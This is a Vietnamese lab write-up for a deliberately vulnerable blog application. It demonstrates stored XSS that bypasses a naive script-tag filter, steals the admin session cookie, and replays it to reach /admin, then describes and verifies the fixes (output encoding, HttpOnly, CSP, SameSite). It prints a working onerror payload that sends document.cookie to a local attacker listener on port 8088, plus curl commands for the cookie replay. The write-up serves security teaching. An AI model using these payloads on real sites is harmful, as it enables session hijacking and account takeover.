# Kịch bản 1. Stored XSS → đánh cắp cookie → chiếm phiên

Tài liệu này trình bày kịch bản, quy trình kiểm chứng, kết quả và biện pháp phòng thủ. Quy ước môi trường chung nằm trong [hướng dẫn kịch bản Web](../README.md).

## Lý thuyết

Dữ liệu do người dùng gửi (nội dung bình luận) được lưu vào cơ sở dữ liệu rồi hiển thị lại cho người khác. Nếu máy chủ không mã hóa đầu ra, mã script của kẻ tấn công được lưu sẵn và tự chạy trong trình duyệt của mọi người xem bài — đây là XSS lưu trữ (stored). Khác với bộ lọc danh sách đen (chỉ chặn vài mẫu), mã hóa đầu ra mới là biện pháp đúng.

## Kỹ thuật và mục tiêu khai thác

Cấu hình có lỗi áp một **bộ lọc ngây thơ chỉ cắt thẻ `<script>`** rồi lưu nguyên văn và in ra không mã hóa. Vì vậy:

- Payload `<script>…</script>` bị bộ lọc cắt (không chạy).
- Kẻ tấn công **vượt lọc** bằng vector không dùng thẻ script, ví dụ `<img src=x onerror=…>` hoặc `<svg onload=…>`.
- Mục tiêu: chèn mã đọc `document.cookie` (ở cấu hình có lỗi, cookie phiên **không đặt HttpOnly** nên JavaScript đọc được) và gửi sang máy của kẻ tấn công ở cổng `8088`. Có cookie phiên, kẻ tấn công **phát lại để chiếm phiên** mà không cần mật khẩu.

**Mã nguồn liên quan:** [`app/src/Controllers/PostController.php`](../../../../app/src/Controllers/PostController.php) (lọc đầu vào ở chế độ có lỗi), [`app/views/post.php`](../../../../app/views/post.php) (kết xuất bình luận), [`app/src/Core/Security.php`](../../../../app/src/Core/Security.php) (`stripScriptTags`), [`app/src/Core/Session.php`](../../../../app/src/Core/Session.php) (cờ cookie).

## Môi trường và dữ liệu thử

Đăng nhập bằng `bien`. Bài viết `id=1` đã xuất bản và cho phép bình luận. Nạn nhân là `admin` khi mở bài viết đó.

## Cách thực hiện

Bước 1 — payload `<script>` bị bộ lọc chặn (đối chứng):

```bash
curl -sS -b "$JAR" --data-urlencode "post_id=1" \
  --data-urlencode "body=XIN<script>alert('x')</script>CHAO" "$BASE/comment"
curl -sS "$BASE/post?id=1" | grep -o "XIN[^<]*CHAO"   # chỉ còn "XINCHAO"
```

Bước 2 — vượt lọc và đánh cắp cookie bằng `<img onerror>`:

```html
<img src=x onerror="new Image().src='http://localhost:8088/steal?c='+encodeURIComponent(document.cookie)">
```

Gửi chuỗi trên làm nội dung bình luận cho bài `id=1`. Khi nạn nhân (`admin`) mở bài viết, trình duyệt của họ gửi cookie phiên sang cổng `8088`.

Bước 3 — kẻ tấn công đọc cookie đánh cắp từ nhật ký máy thu:

```bash
docker compose logs attacker | grep -o '/steal?c=[^ ]*'
```

Bước 4 — phát lại cookie để chiếm phiên quản trị (không cần mật khẩu):

```bash
curl -s -H "Cookie: ATUDBLOG_SID=<mã đánh cắp>" "$BASE/admin" -o /dev/null -w '%{http_code}\n'  # 200
```

## Kết quả trên cấu hình có lỗi

- Payload `<script>` bị cắt, nhưng `<img onerror>` nằm nguyên trong HTML và thực thi khi mở bài.
- Nhật ký máy `8088` ghi lại `ATUDBLOG_SID` của nạn nhân.
- Phát lại cookie đó truy cập được `/admin` (HTTP `200`) với danh tính `admin`.

## Biện pháp phòng thủ (cấu hình đã vá)

Phòng thủ nhiều lớp, mỗi lớp đủ sức chặn chuỗi tấn công:

1. **Mã hóa đầu ra theo ngữ cảnh HTML** bằng `htmlspecialchars` (`ENT_QUOTES`): payload hiển thị thành văn bản, không thực thi. Đây là biện pháp chính; không dựa vào bộ lọc danh sách đen.
2. **Cookie `HttpOnly`**: JavaScript không đọc được cookie phiên nên không đánh cắp được.
3. **CSP `script-src 'self'`** và **SameSite=Strict**: chặn tải/gửi dữ liệu sang nguồn ngoài.

## Kết quả trên cấu hình đã vá

```bash
curl -sS "$BASE/post?id=1" | grep -n "onerror"
```

Payload hiển thị dưới dạng chuỗi đã mã hóa (`&lt;img …&gt;`), không thực thi; nhật ký máy `8088` không nhận thêm yêu cầu `/steal`; cookie phiên có cờ `HttpOnly`.

## Dọn dữ liệu sau kiểm thử

```bash
docker compose down -v
docker compose up -d --build
```

## Ảnh minh chứng

**Stored XSS: nhập payload tại ô bình luận.**

![Nhập payload Stored XSS](evidence/07-stored-xss-nhap.png)

**Stored XSS: kết quả trên bản có lỗi.**

![Kết quả Stored XSS](evidence/08-stored-xss-ket-qua.png)

**Stored XSS: kết quả trên bản đã vá.**

![Stored XSS đã vá](evidence/21-stored-xss-da-va.png)
